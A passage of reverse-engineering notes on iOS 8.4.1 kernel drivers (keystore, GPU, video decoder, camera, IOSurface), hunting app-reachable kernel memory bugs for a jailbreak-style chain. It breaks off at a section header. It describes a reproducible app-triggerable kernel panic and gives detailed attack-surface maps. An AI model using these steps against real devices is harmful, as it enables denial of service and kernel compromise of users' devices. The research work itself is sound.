The 20-byte prefix is **not** SHA1 of the visible fields (checked several
framings), i.e. it is a keyed MAC over class/flags/path. Tokens are
deterministic within a boot (the same class+path produced the same token for
uid 0 and uid 501), so they are replayable if some process can be induced to
issue one, but they cannot be forged offline.

Reproducers: `poc/ext_test.c`, `poc/ext_test2.c`.

---

## 18. Where the sandbox-bypass question stands, 2026-11-15

Closed: self-issued exception-class extensions, extension-token forgery,
AMFI user client, HID/sensor user clients, camera (`AppleH4CamIn`), CDMAAES.

Open and stock-reachable: the SGX543 user clients (§16). The kernel method
surface is small (one zero-arg and one variable-struct method per class), so
the more promising part is the shared-memory/ring protocol, which needs a
dedicated audit.

Still sandbox-gated and non-public: `IOHIDEvent::withBytes` (needs
`IOHIDEventServiceUserClient`, denied to stock apps) and `IODARTMapper`
getMappings.

---

## 19. `AppleKeyStoreUserClient` dispatcher mapped — 53 selectors, 2026-11-15

This is the largest stock-allowed kernel surface and, like AMFI, it had only
been spot-probed ("mostly NotPrivileged") and never mapped.

Kext: `com.apple.driver.AppleKeyStore`, kernelcache file 0xc8f000, `__TEXT` VA
0x80cd7000 (size 0x14000). The UC class is `AppleKeyStoreUserClient`.
`externalMethod` wrapper is at 0x80cdc6f8: it takes `[this+0xac]` (an
IOCommandGate) and does `runAction(action = 0x80cda850, selector, args)`, so
all methods are serialised on the gate and the real dispatcher is
`0x80cda850`.

Dispatcher shape (0x80cda850):
* bounds `selector <= 0x34` (53 selectors);
* `TBH [pc, sel, lsl #1]` jump table at 0x80cda8be, mapped as:
  `0 9c2, 1 9e0, 2 9ea, 3 a6a, 4 b00, 5 b3a, 6 bb4, 7 c16, 8 b230, 9 c7e,
   10 cd4, 11 d1a, 12 d62, 13 de2, 14 e6a, 15 ea8, 16 ecc, 17 b35c, 18 aeda,
   19 af5c, 20 af94, 21/22 a992, 23 afd4, 24 b062, 25 b098, 26 b0de, 27 b114,
   28/29 bda6 (no-op), 30 b14a, 31 b1c4, 32 b228, 33 b270, 34 b2de, 35 b35a,
   36 b3de, 37 b438, 38 b468, 39 b4ea, 40 b57c, 41 b610, 42 b664, 43 b73c,
   44 b800, 45-48 a928, 49 b8aa, 50 b942, 51 ba98, 52 a928` (addresses are
  `0x80cdXXXX`).

`IOExternalMethodArguments` offsets in this build (settled from the kernel
validator 0x80328c20 and the keystore handlers):

```
+0x14 scalarInput          +0x18 scalarInputCount
+0x1c structureInput       +0x20 structureInputSize
+0x24 structureInputDescriptor
+0x28 scalarOutput         +0x2c scalarOutputCount
```

Helpers:
* 0x80cda6a8: wraps `structureInput` into an `OSData` (length preserved) via
  `0x80ce9710`; if a descriptor is present it maps at most 0x1000 and copies.
* 0x80cda644: resolves a keybag handle (`-1/-2/-3` are special; other values
  pass through when `[this+0x8b]` is set).
* 0x80cda3a4: reads an entitlement's boolean value out of the client's
  entitlement dictionary at `[this+0xa8]`; returns 0 when the dict or key is
  absent.

Entitlement-gated selectors (call 0x80cda3a4):
`2, 19, 34, 36, 37, 38, 39, 41, 42, 44, 45, 46, 47, 48, 49, 50, 51, 52`.
The entitlement strings used include `com.apple.keystore.escrow.create`,
`com.apple.keystore.device`, `com.apple.keystore.device.verify`,
`com.apple.keystore.obliterate-d-key`, `com.apple.keystore.stash.access`,
`com.apple.keystore.auth-token`, `com.apple.keystore.fdr-access`,
`com.apple.keystore.access-keychain-keys`, etc.

Un-gated selectors that take a structure and hand it to the keybag core:
`6, 9, 10, 11, 12, 18, 25, 30, 33, 40, 43`.
Note that the structure is always wrapped in an `OSData` with its explicit
length (0x80cda6a8) and the core receives the length alongside it
(e.g. 0x80cd8e8c calls `getLength` on the object before the call), so the
obvious "short struct -> fixed-size header read" bug is not present in the
handlers read so far. Remaining work: audit the keybag core
(0x80cd8ddc / 0x80ce3d7c / 0x80ce3e84) and selectors 30/33/40/43 which pass
two scalars plus a structure.

Still a large, stock-reachable surface; nothing exploitable found yet.

---

## 20. Scaler `user_k2k_tests` — the "user pointer" worry is resolved, 2026-11-15

Follow-up to §6/§7, which left open whether
`IOSurfaceAcceleratorClient::user_k2k_tests` is handed `structureInput` (a
kernel copy) or `scalarInput[0]` (a raw user pointer).

Kext: `com.apple.driver.AppleM2ScalerCSC`, `__TEXT` 0x8054e000. The UC class
vtable is at 0x8056f2a0; it does **not** override `externalMethod` (+0x348 =
0x80328c21) or `getExternalMethodForIndex` (+0x37c = 0x80325dfd). Instead it
overrides the old-style `getTargetAndMethodForIndex` at vtable+0x384
(= 0x8054f65c), which returns 24-byte `IOExternalMethod` entries from a
runtime-built table (`*(0x80571f48)`; the slot is in `__common` and zero in
the file).

`user_k2k_tests(K2KTestsArguments *arg, IOByteCount len)` at 0x8054f610:
```
if (!arg) return kIOReturnBadArgument;
if (len != 0x1000) return kIOReturnBadArgument;
if ((*(u32 *)arg) >> 10) return kIOReturnBadArgument;   // *arg < 0x400
return provider->user_k2k_tests(arg);                   // 0x80556c38
```
A pointer *and an explicit length* are passed together, so this is the
structure path (`args->structureInput`, `args->structureInputSize`), not a raw
scalar. The earlier on-device 0x1000-struct test reaching 0x80556c38 (and
returning 0xE00002E2 from the service) is consistent with this. So this is not
the user-pointer kernel primitive it resembled; the remaining question is only
what 0x80556c38 does with a validated 0x1000-byte structure (service-side
self-test, low priority).

---

## 21. Keybag core and GPU clientMemoryForType — checks, 2026-11-15

Keybag core: selectors 9-11/18/25/30/33/40/43 all funnel through
0x80cd8ddc, which builds a parameter block and calls 0x80ce4668. That function
looks up the locker/keybag by handle, validates `[locker+0x80]/[+0x84]`
against the caller's uid, then switches on the operation type (0..6, TBH) and
on `[locker+0xc8]` (state). Buffer lengths travel in the frame (`[sp+8]` etc.)
alongside the pointers, and the OSData wrapper already carries the length, so
there is no length-less fixed-header read at this level. A full audit of the
per-operation bodies (0x80ce4668..0x80ce4bxx) remains, but the entry contract
is length-carrying.

GPU memory mapping: the accelerator classes override
`clientMemoryForType` (vtable +0x370) at 0x80aacf68. It switches on `type`:
* type 0: returns the existing descriptor at `[this+0x100]`;
* types 1/2: size a descriptor from the *internal* frame-size field
  `[this+0x150]` (`(0xfff + ((sz>>6)<<4)) & 0x7ffff000`, and `sz<<1`
  respectively), allocate it, then copy frame state from
  `[this+0x130]/[this+0x134]`; `type >= 3` returns kIOReturnBadArgument.
No user-supplied address or length reaches `IOMemoryDescriptor` creation, so
the accelerator map path does not expose an arbitrary-physical-memory
primitive.

End of this pass: the two large stock surfaces (AppleKeyStore, SGX) are
enumerated and their entry contracts are documented; no memory-safety
primitive was found in the paths checked. Remaining depth: the per-operation
keybag bodies and the GPU command-ring/event-machinery parsers.

---

## 22. GPU ring decode, first step: stock-reachable kernel panic in `clientMemoryForType`, 2026-11-15

Attempted the runtime half of the ring decode: open `SGXDriver543RC2` and call
`IOConnectMapMemory(conn, type, task, &addr, &size, kIOMapAnywhere)` for
types 0..4, then dump the mapped bytes.

Result: the first `IOConnectMapMemory` (on a **freshly opened type-0
`IMGSGXGLContext`**, with no GPU client setup done) panicked the kernel. The
device rebooted and came back; probe binary `gpu_map1` was the panicking task
(pid 9306).

Panic (2026-11-15-102059.panic.ips, copied to lab):
```
panic(cpu 1 caller ...): kernel abort type 4: fault_type=0x1, fault_addr=0x0
r0: 0x0  (NULL)   pc: 0x868ad390  lr: 0x868ad13b
Kernel slide 0x5e00000 -> pc 0x80aad390
Panicked task: pid 9306 gpu_map1
```
`0x80aad390` is inside `IOAcceleratorFamily` `clientMemoryForType`
(0x80aacf68). The faulting sequence:

```
0x80aad368  ldr  r6, [r4, #0x138]      ; fSomething (descriptor/buffer)
0x80aad36c  cmp  r6, #0
0x80aad36e  beq  0x80aad3da
0x80aad370  ldr  r0, [r6]              ; r6->vtable
0x80aad372  ldr  r1, [r0, #0xdc]
0x80aad378  blx  r1                    ; virtual call
0x80aad37a  str  r0, [r4, #0xec]
0x80aad37e  ldr  r1, [r4, #0x13c]
0x80aad382  bic  r1, r1, #3
0x80aad386  add  r0, r1
0x80aad388  str  r0, [r4, #0xf0]
0x80aad38c  ldr  r0, [r4, #0x138]      ; re-read -> 0
0x80aad390  ldr  r1, [r0]              ; NULL deref
```

So `[uc+0x138]` is non-NULL at the check, the virtual call at vtable+0xdc
returns, and the field is NULL when re-read two instructions later (the callee
most likely clears it, or the first read was of a different aliased slot). The
re-read is not re-validated.

Impact: a **stock-reachable kernel panic (DoS)**. `IOAccelDevice` /
`IOAccelContext` are on the stock allowlist (§16), and `IOServiceOpen` +
`IOConnectMapMemory(type 0)` on a fresh context is enough; no GPU setup, no
entitlement, no sandbox escape required. It is **not** a memory-corruption
primitive (fault is a read of NULL), so it does not by itself advance the
kernel-r/w goal, but it is a genuine new stock surface result and shows the
accelerator map path is reachable pre-initialisation.

Consequence for the ring decode: the user-client map path cannot be used as a
shortcut to the ring without first reproducing the GPU client bring-up
(libGPUSupport's context/device setup), because `clientMemoryForType` assumes
that state and NULL-derefs otherwise. The sane next step is therefore static:
decode the ring structure from `IOAccelFIFOChannel` / `IOAccelEventMachine`
(`IOAcceleratorFamily-158.7`) and the SGX submit path, then decide whether a
bring-up can be done from the client API without the private framework.

Probe: `poc/gpu_map.c` (do **not** run it again on this device as-is).

---

## 23. GPU ring format, first cut (static), 2026-11-15

From `IOAccelFIFOChannel::logRingBuffer` (0x80aab3d0) and its neighbours in
`IOAcceleratorFamily-158.7`:

Channel fields (offsets from the channel object):
```
+0x14  fRingTail / cursor (advanced by the enqueue helper)
+0x18  fRingHead (start of the walk)
+0x20  fRingEntryBytes
+0x28  fRingBuffer (base)
+0x2c  fRingEnd
```

The log format string 0x80abf2a8 is
`"%s enter: fRingBuffer=%p, fRingEnd=%p, fRingEntryBytes=%d."`, logged with
`[+0x28], [+0x2c], [+0x20]`, confirming the field meaning.

Entry header (0x20 bytes), from the per-entry log string 0x80abf316
`"entry=%p, ctx=%p, stamp_idx=%d, stamp=%d, word_count=%d"`:
```
+0x00  ctx          (pointer, logged first)
+0x08  stamp_idx
+0x14  stamp
+0x18  word_count   (payload words following the header)
```
The payload words start at `entry + 0x20`.

Ring walk (0x80aab450): start at `[+0x18]`, store into `[+0x14]`, then for each
entry call `[channel+0xc]->[0x1e8]->vtable[0x94](entry + 0x20)` and advance by
`[+0x20]`, wrapping `[+0x14]` from `[+0x2c]` back to `[+0x28]` until it equals
the head. The GPU-hang path (0x80aab49c) is the same walk plus
`[channel]->vtable[0x80]` (`collectEvents`), then `"GPU hang: %s"` /
`"Trying restart GPU ..."` and a restart report.

So the kernel-side parser consumes attacker-writable ring entries of the form
`{ctx, ..., stamp_idx, ..., stamp, word_count, payload[word_count]}`. The
remaining work is to reach a live ring: `clientMemoryForType` requires the GPU
client bring-up (§22), so this is either (a) reproduce the libGPUSupport
device/context setup through the public IOKit surface, or (b) audit the
`collectEvents` / event-machine parser for a bug reachable at the *next*
natural GPU submission (e.g. via an ordinary GL app), which does not need the
ring to be mapped by us.

---

## 24. Novelty check and SGX event machine, 2026-11-15

Novelty of the IOSurface route: the public iOS 8.4.1 jailbreaks (Home Depot,
EtasonJB) use the **Trident** chain (tihmstar: "I ported the Trident exploits
to 8.4.1"). So CVE-2017-6979 on 8.4.1 would be an *unpublished
implementation of a public bug*, not a new finding. The bug, the technique and
the app-reachability of IOSurfaceRoot are all public.

SGX event machine (the only attacker-data parser without a public CVE):
`collectEvents` is at 0x80aaf6d0-ish (log site 0x80aaf83a). It walks the
event list at `[obj+0x60]` (head, doubly linked via `[ev+4]`/`[ev+8]`),
unlinks consumed events, and writes 4CC tags into fresh events at
`[ev+0x20]`: `EVDT` (0x44545645), `EVTL` (0x4c545645), `EAD` (0x444145),
`IVE` (0x455649). It retries up to 1000 times with a short delay and logs
`"exhaustive event collection failed!"` / `"collectEvents"` on failure.

So the kernel-side flow is: user writes commands into the FIFO ring (§23
entry format) -> GPU DMA executes and writes event records -> kernel
`collectEvents` unlinks and consumes them. The event records themselves are
**GPU-written**, not directly user-written, unless the event buffer can be
mapped and forged (which requires the GPU client bring-up that
`clientMemoryForType` assumes, §22).

Remaining practical routes on this surface:
(a) reproduce the libGPUSupport device/context bring-up through the public
    IOKit methods so a ring/event mapping is legal, then forge events; or
(b) drive a normal GL submission and audit/race the event consumption path
    (stamps, channel indices) for a kernel bug — no mapping needed, but the
    attacker control is indirect.

---

## 25. SGX event machine: per-channel arrays and an unchecked index, 2026-11-15

The event-machine objects are `IOAccelEventMachine` and its six variants
(Basic/Equal/Fast/List/Single/...), each with a 0x150-byte vtable block in
`__DATA __const` around 0x80ac18b0..0x80ac20e0. The vtable slot at
**vptr+0x60** (symbol+0x68) is the same function in all six:
`0x80aaf590`.

That function (`signalEvent`-like) does, without a visible bounds check:

```
r1  = index (argument in r1)
r4  = *( [em+0x14] + index*4 )    ; per-index pointer, then dereferenced as an object
r0  = [em+0x24]
r1  = *( [em+0x24] + index*4 )    ; per-index u32 counter
...
*( [em+0x24] + index*4 ) = counter + 1
if (counter == 0) [em]->vtable[0xe8](em, index)
...
on completion:
  *( [em+0x24] + index*4 ) -= 1
  if (0) [em]->vtable[0xec](em)
```

So the index drives:
* a **pointer load** from an array at `[em+0x14]` that is then used as an
  object (`[r4]->vtable[...]` is invoked later), and
* an **increment/decrement RMW of a u32** at `[em+0x24] + 4*index`.

If `index` were attacker-controlled and out of range this is an OOB read of a
pointer plus a limited (increment/decrement) OOB write — a promising primitive
on paper.

The function before it (0x80aaf548) shows the arrays are sized by
`[em+0x18]`: it allocates `[em+0x14] = IOMalloc(count*4)` when count != 1 and
fills `count` entries, so a correct caller must pass `index < count`.

Open question (the gating one): **where does the index come from?** The ring
entry itself carries `stamp_idx` and `ctx` (user-written by the GL driver,
§23), and the event machine is exactly what consumes ring events, so the next
step is to identify `signalEvent`'s real callers among the six variant
vtables and determine whether the index is (a) the kernel-assigned channel
number (safe), or (b) derived from a ring/event field (exploitable).
Generic `ldr [x,#0x60]; blx` call sites are numerous and inconclusive; the
six variant vtables each override surrounding slots, so the call can be
localised by matching the caller's vtable pointer to a variant class.

Status: strongest lead on the novel surface, not yet a confirmed bug.

---

## 26. Correction: the "unchecked index" lead is NOT confirmed, 2026-11-15

Follow-up to §25. The function at 0x80aaf590 really does index
`[em+0x14]` (pointer array) and `[em+0x24]` (u32 counters) by its r1 argument
with no bounds check, and a `__cxa_pure_virtual`-filled table at 0x80ac18b0
does contain 0x80aaf591 at offset +0x68. But the binding to the vtable slot
`vptr+0x60` does **not** survive verification:

* caller scanning (double load `[obj]` then `[vptr+0x60]`, single- or
  two-register forms) found no caller that passes an index in r1;
* the one cross-kext candidate, 0x80ad4ea8 in `IMGSGX543RC2`, is
  `[obj]->vtable[0x60](obj, obj)` — r1 is the object pointer (set by
  `mov r1, r0` after a factory call), not an index. If that slot were
  0x80aaf590 it would immediately index by a kernel pointer and crash, which
  the driver does not do in normal operation.

So either the vtable address point is not 0x80ac18b0 (offset +0x68 is then
meaningless), or the 0x80aaf591 entries sit in a table that is not the
instance vtable. Either way the "attacker-influenced channel index" reading is
**unproven**; treat §25 as a code-observation only, not a vulnerability lead.
The event-machine object's real instance vtable still needs to be identified
(e.g. via the factory 0x80ada808 that creates the object stored at
`[channel+0x9c]`) before this path can be judged.

---

## 27. Identification step: the lead is dead, 2026-11-15

The factory that creates the object at `[channel+0x9c]` is not a local
function: `0x80ada808` is a **stub** (`movw/movt ip; add ip,pc; ldr ip,[ip];
bx ip`) whose GOT slot is 0x80add0b8, i.e. an imported kernel routine
(`OSMetaClass::alloc`-class). The call site (0x80ad4e94) is:

```
r2 = *(provider + 0x838)      // concrete OSMetaClass*
r1 = [channel + 0x7c]
r0 = r2 ; r2 = 0
bl   0x80ada808               // alloc(metaClass, ...)
[channel + 0x9c] = newObj
[newObj]->vtable[0x60](newObj, newObj)
```

So the object is an instance of whatever `OSMetaClass` the GPU driver stores
at `provider+0x838`, and its `vtable+0x60` is called with `(obj, obj)`.

That directly contradicts the §25 hypothesis: if `vtable+0x60` were
0x80aaf590 it would index its arrays by the object pointer and crash on every
initialisation, which does not happen. Therefore:

* the 0x80aaf591 entries at 0x80ac18b0+0x68 are **not** the instance
  vtable slot; and
* the unchecked-index function's real callers remain unidentified (the
  `vtable+0x60` user is an init-like method taking the object itself).

Conclusion: the event-machine "unchecked channel index" is **not a confirmed
lead**. The remaining way to settle it would be to recover the concrete
class from `provider+0x838` (runtime data) and its vtable, which is not
available statically and is not worth further blind RE at this point.

Net result of the novel-surface hunt: no stock-reachable memory-corruption
primitive was confirmed in the SGX driver or the event machine. The only
stock-reachable kernel write route on this build that is actually demonstrated
is the public IOSurface race (§ earlier), which is a port, not a discovery.

---

## 28. GPU clientMemoryForType panic: exact path, novelty, exploitability, 2026-11-15

Exact path (IOAcceleratorFamily, `clientMemoryForType`, type 0):

```
0x80aad13a  ldrd r8, sb, [r4, #0x13c]   ; r8 = [uc+0x13c], sb = [uc+0x140]
0x80aad13e  cmp  r8, sb
0x80aad140  bhs.w 0x80aad38c            ; if tail >= end -> unchecked path
...
0x80aad38c  ldr.w r0, [r4, #0x138]      ; buffer descriptor
0x80aad390  ldr   r1, [r0]              ; NULL deref when [uc+0x138] == 0
```

On a freshly opened context both counters are 0, so `0 >= 0` takes the
`bhs` branch, which goes **straight to the unchecked load** and skips the
NULL test that the other path does at 0x80aad36c. So the bug is an
init-order / missing-NULL-check in the "ring has no room" branch.

Exploitability: not influenceable. `[uc+0x138]` is a buffer descriptor that is
only allocated during GPU client bring-up; on a fresh context it is NULL and
the faulting value is always NULL. The branch condition is `0 >= 0` (not
attacker-controlled), so there is no path to make the dereferenced pointer
non-NULL or attacker-chosen. On iOS, page 0 is not mappable by an app
(and iOS 8 has no user-mappable zero page), so the NULL deref cannot be
converted into a controlled virtual call, unlike the macOS IntelAccelerator
case below.

Novelty: **not novel as a class.** Public material already covers this shape:
* Muirey03, "IOAcceleratorFamily null-deref" (gist 8956c5a6e68b0b22677f27e174021013):
  null deref in the accelerator family when shared memory fails to map
  (`IOAccelShared2::create_shmem`), i.e. same kext family/pattern;
* Project Zero issue 42450383, "OS X IOKit kernel code execution due to NULL
  pointer dereference": `IOConnectMapMemory` on IntelAccelerator with memory
  type 3 hits a NULL deref that calls a virtual function — the exact
  API/primitive shape, on macOS;
* exploit-db 39380, `IOAccelContext2::connectClient` NULL dereference.

Our instance is a different spot (type-0 ring path, unstarted context) but the
same family, same API and same "NULL + virtual call" pattern, and it is
DoS-only on iOS. So the GPU panic does **not** upgrade to a novel vulnerability
either.

Final novel inventory after this check:
* `IOHIDEvent::withBytes` — non-public kernel bug; sandbox-gated; read/DoS.
* `IODARTMapper` getMappings leak — non-public; sandbox-gated; read-only.
* Base-class `iokit-open` allowlisting observation (§16) — sandbox model, not a bug.
* Everything else is public, by design, or a DoS of a publicly-known class.

---

## 29. Can the gated findings be pushed via a daemon? No — profile-wide check, 2026-11-15

Pulled the full 8.4.1 profile set (102 profiles, malus-security/ios-sandbox-profiles,
iPad2,1_8.4.1_12H321, same build 12H321) and grepped every profile for the two
gated user-client classes:

```
grep -rl IODARTMapperClient      -> (none)
grep -rl DART                    -> (none)
grep -rl IOHIDEventServiceUserClient -> (none)
grep -rl IOHIDEvent              -> (none)
```

So **no sandboxed process on the system** is allowed to open either gated
class — not the app, not mediaserverd, not backboardd, not any daemon in the
set. `mediaserverd.sb` does allow `IOHIDResourceDeviceUserClient` and
`IOHIDLibUserClient`, but not `IOHIDEventServiceUserClient`; nothing allows
the DART mapper at all (the DART is driven by kernel drivers; the mapper
client is a debug/utility interface).

Consequences:
* Compromising a *sandboxed* daemon does **not** unlock `withBytes` or the
  DART leak — the daemon's own profile forbids the classes, and sandbox rules
  are independent of uid.
* Pushing either finding therefore requires code execution in an
  **unsandboxed** process (launchd/amfid-class), or an extension issued by an
  entitled process, or a kernel bug.
* The mach-service audit is still worth doing, but only as a route to a
  *different* primitive reachable inside that daemon's own allowed classes
  (e.g. mediaserverd may open AppleAVE / H3H264VideoEncoder / AppleH4CamIn in
  its profile — its own kernel attack surface), not as a route to the two
  gated bugs.

Also confirmed at the same time: the app profile allows only
`iokit-get-properties` and `iokit-open` (no `iokit-set-properties`), and the
stock allowlist's only escape hatch is the
`com.apple.security.exception.iokit-user-client-class` extension.

Net: the two non-public kernel bugs are effectively post-jailbreak/root-only
on 8.4.1. They are valid findings for a writeup, but they cannot be part of a
stock-app chain.

---

## 30. mediaserverd-only surface: AppleVXD390 user client mapped, 2026-11-15

Rationale (option 2): an app cannot open mediaserverd's classes, but an app
*can* drive them through VideoToolbox (VTDecompressionSession with a crafted
H.264 stream), so the bitstream/parameter data is attacker-controlled even
though the UC open is mediaserverd's. The interesting classes unique to
`mediaserverd.sb` are the video codecs and camera, not the ones apps already
have.

On this A6 device (`poc/codec_probe.c`):
* `AppleVXD390` exists; `IOServiceOpen(type 1)` -> `AppleVXD390UserClient`
  (type 1 only; 0/2/3 return kIOReturnNotPermitted / Unsupported).
* `AppleH4CamIn` exists (types 0-3 all create `AppleH4CamInUserClient`).
* `IOAccessoryManager` exists.
* `AppleAVE`, `AppleAVE2`, `H3H264VideoEncoderDriver`, `H6...`, `AppleVXD375`,
  `AppleVXD393`, `AppleVXE380` are absent on this device.

Kext: `com.apple.driver.AppleVXD390`, kernelcache file 0x5d5000, `__TEXT`
0x8061d000 (0x20000).

UC vtable 0x8063d510; `externalMethod` 0x80620d40. Dispatch table at
0x8063d8f0, 10 selectors (20-byte `IOExternalMethodDispatch`), all
scalar-in 0:

| sel | structIn | structOut | handler | note |
|-----|----------|-----------|---------|------|
| 0 | 0xc0 | 0x28 | 0x80620f18 | |
| 1 | 4 | 0x108 | 0x80621164 | |
| 2 | **0x86c** | **0x41c** | 0x80621284 | main decode parameter block |
| 3 | 8 | 4 | 0x80620cad | value at in[0] must be <= 0x80 |
| 4 | 4 | 4 | 0x80620cd1 | value at in[0] must be <= 0x80 |
| 5 | 0x61c | 4 | 0x80620cf5 | **`bx lr` no-op** (declared input unused) |
| 6 | 4 | 4 | 0x80620cf9 | |
| 7 | 0x10 | 4 | 0x80620d15 | |
| 8 | 4 | 4 | 0x80620d1d | writes `[this+0x1f0]` to out |
| 9 | 4 | 4 | 0x80620d39 | |

sel2 (`0x80621284`) is the one that takes the decoder parameter block. First
observations from the head of the handler:
* offsets/lengths at `in+0x14` and `in+4` are validated against internal size
  `[this+0x1b8]` (non-negative, < size, and `off+len <= size`), then against
  `[this+0x218]` for the second buffer;
* it reads a 32-bit word at `in+0x868` and requires `<= 0x100` — that is the
  last 4 bytes of the 0x86c input, so size-tight but in bounds;
* a mode field `[this+0x254]` (0..4) selects one of four codec paths
  (0x8061fb1c / 0x8061fb78 / 0x8061fce8 / 0x8061fbf4) via TBB;
* pointers into the parameter block (`in+0x18`, `in+0x58/0x60`, `in+0x68`,
  `in+0x468`) are passed to those paths, which is where the remaining audit
  has to go.

So the kernel side parses a *pre-parsed* parameter block (VideoToolbox does
the bitstream parsing in-process), which limits but does not eliminate the
surface: the block carries offsets, sizes, mode selectors and four codec
sub-structures. Next: audit the four codec paths for length/index fields used
without validation, and the sel0/sel7/sel9 handlers.

---

## 31. AppleVXD390 sel2 codec paths audited — interface is tightly validated, 2026-11-15

Follow-up to §30. The four mode paths selected by `[this+0x254]`:

* **mode 0** (0x8061fb1c): indexes `[this + arg*4 + 0x70]`, rejects -1,
  forwards to `[codec]->vtable[0x348]`.
* **mode 1** (0x8061fb78): indexes `[this + arg*4 + 0xc4]`, rejects -1, then
  `[codec]->vtable[0x350]` with a fixed count 2 or 4 depending on a
  sub-selector.
* **mode 3** (0x8061fbf4): the interesting one. It copies two arrays out of the
  parameter block:
  ```
  fp = arg                      ; count from param+0x868
  if ((u32)(fp-1) > 0xff) error ; fp in 1..0x100
  memcpy(sp+0xc20, param+0x68, fp*4)    ; source range 0x68..0x868
  memcpy(sp+0x820, param+0x468, fp*4)   ; source range 0x468..0x868
  ```
  The destination stack buffers are 0x400 each (sp-0x1028 frame), the source
  ranges are exactly adjacent and end at the validated count word, and the
  count is clamped to 0x100. **No overflow.**
* **mode 2** (0x8061fce8): checks the object at `[this+0x908]` and the slot at
  `[this + arg*4 + 0xc4] != -1`, then forwards to `[obj]->vtable[0x354]` with
  selector 6 and the block pointers.

Combined with the offset/length checks against `[this+0x1b8]` / `[this+0x218]`
noted in §30, the AppleVXD390 user-client parameter interface appears
**deliberately validated**: counts are clamped, source ranges are sized from
the same constants, and the 0x86c block layout (arrays at +0x68 and +0x468,
count at +0x868) is self-consistent. No memory-safety bug found in this pass.

That is a useful negative: the video-decoder UC is not a soft target, which is
consistent with it having been fuzzed for years. The remaining, less-mined
mediaserverd-only classes are `AppleH4CamInUserClient` and
`IOAccessoryManagerUserClient` (both present here, both camera/accessory data
paths), plus the codec object methods behind vtable +0x348/0x350/0x354.

---

## 32. AppleH4CamIn: a variable-count camera parameter array (best lead so far), 2026-11-15

Kext `com.apple.driver.AppleH4CamIn` at kernelcache file 0x9b0000, `__TEXT`
0x809f8000 (0x10000). UC vtable 0x80a05500, `externalMethod` 0x80a00b68 with a
40-entry dispatch table at 0x80a058e0 (selectors 0..0x28). `IOAccessoryManager`
(kext at file 0x7e6000, `__TEXT` 0x8082e000, UC vtable 0x8083f2d0,
`externalMethod` 0x8083713c) has 16 selectors, all scalar except sel11 (6 bytes).

The interesting entry is H4CamIn **sel5**: its dispatch entry declares
`structureInputSize = 0xffffffff` (variable), so the kernel does no size
check — the handler must validate it. Handler 0x80a007b8:

```
size = args->structureInputSize          ; [args+0x20]
q    = (size * 0x38e38e39) >> 35         ; size / 36
if (size != 36*q) return kIOReturnBadArgument
runAction(0x809fc6a4, args->structureInput,
          q /*count*/, args->scalarInput, ...)
```

So the input is an **array of 36-byte elements** with a validated count, and
the real worker (0x809fc6a4, invoked through the provider's command gate) is a
parser that walks the array, allocates an internal command block
(`[provider+0xb8]`, 0x180-byte unit at 0x80a01314) and copies each element into
it. This is the first genuine attacker-controlled, variable-length array parser
found in the mediaserverd-only surface — camera parameter sets are exactly the
kind of data an app can influence (AVCaptureSession / camera client).

Next: audit the worker 0x809fc6a4 (loop body starting near 0x809fc976 and the
per-element copy at 0x809fc72e) for fields inside the 36-byte element that are
used as lengths/indices into the internal block.

---

## 33. AppleH4CamIn worker loop: element layout and handling, 2026-11-15

Follow-up to §32. The worker 0x809fc6a4 iterates `i = 0..count-1` over the
36-byte element array (`r5 = structureInput + i*36`; the `i*9 << 2` at
0x809fc73e is exactly that) and per element:

* copies the first 16 bytes (`vld1.32 {d0,d1}`) and reads `+0x10`, `+0x14`,
  `+0x18`, `+0x1c`, `+0x20` into the local command block (`sp+0x54..`);
* passes `element[+0x10]` as the argument to `provider->vtable[0x350]`
  (0x809fc78e..0x809fc7a4), i.e. it is treated as a **handle/ID**, not a
  length: the returned object is then queried with `vtable[0x110]`,
  `vtable[0x64]` (getLength) and `vtable[0x54]` (address), and
* calls 0x809f8d00 with `(structureInput, obj, outPtr, outPtr2)`.

The count is validated (`size % 36 == 0`), the element index is derived from
the loop counter (not from element data), and the source array is exactly
`count*36` bytes in the kernel copy. So the array walk itself is in bounds.
What is still worth checking is whether the handle at `element[+0x10]` is
validated to belong to this client before `vtable[0x350]` resolves it (a
cross-client handle would be a confused-deputy bug, not a buffer overflow),
and what 0x809f8d00 does with the queried length/address.

Status: no memory-safety bug found in the H4CamIn variable-array path either;
the interface follows the same "validate count, then treat fields as IDs"
pattern as VXD390. The remaining unchecked-looking surface on this device is
therefore the scalar-based selectors of H4CamIn/IOAccessoryManager, which are
much less likely to carry a buffer bug.

---

## 34. H4CamIn handle closed; `IOSurfaceSendRight` checked; AppleKeyStore core pass, 2026-11-15

Three results from the follow-up work.

### 34.1 `[provider+0x8c]` is IOSurfaceRoot, not a per-client handle table
AppleH4CamIn's `start` does
`IOService::nameMatching("IOCoreSurfaceRoot")` / `waitForService`, then stores
the returned `IOService` at `[provider+0x8c]`.  The worker's
`[provider+0x8c]->vtable[0x350](element[+0x10], current_task)` therefore calls
an **IOSurfaceRoot** virtual, not a H4CamIn client table.

IOSurfaceRoot's object vtable is at `0x8053c7d8` (the object ctors at
`0x80536a40..0x80536b30` call `IOService::IOService` and install it; the
`OSMetaClass` ctor for the name "IOSurfaceRoot" is at `0x80536a10`).  Its
`real +0x350` slot is `0x80537358`:

```
0x80537258(root, arg2)          ; find surface by ID (global list; [entry+0x84]==id)
0x80537300(arg1, arg2, entry)   ; slot-table check on [root+0x84]/[root+0x88]
```

`0x809f8d00` then calls `IOSurface::getMemoryDescriptor`, takes the DART
mapper at `[provider+0x94]` and `IODMACommand::setMemoryDescriptor` /
`gen64IOVMSegments`, i.e. the output is an ISP-DART mapping of the surface's
pages.  Even a failed ownership check would yield cross-surface DMA of surface
pages, not kernel memory, and `AppleH4CamInUserClient` is mediaserverd-only
under stock `container.sb`.  **The H4CamIn handle thread is closed as a
non-stock, non-kernel-memory path.**

### 34.2 `IOSurfaceSendRight` (stock-allowed) is a surface-sharing UC
`IOServiceOpen(IOSurfaceRoot, task, type >= 1, &conn)` succeeds but creates no
visible registry child; the object vtable is `0x8053d308` (object ctors at
`0x8053a288`, metaclass name at `0x8053a1d4` = "IOSurfaceSendRight", size
0x88).  It overrides `getTargetAndMethodForIndex` (real +0x37c) at
`0x8053a42c`: selector 0 returns a single static `IOExternalMethod` at
`0x8053d6e0` (`func = 0x8053a3b0`).  That method takes `current_task`
(stub `0x8053a8a0` -> `_current_task`), calls the IOSurface helper
`0x80537258` to find the calling task's client, and looks the surface ID up in
that client's own table (`0x80539944`).  No foreign-surface or kernel-pointer
path was found; it is a send-right/sharing interface, not a primitive.

### 34.3 AppleKeyStore core pass
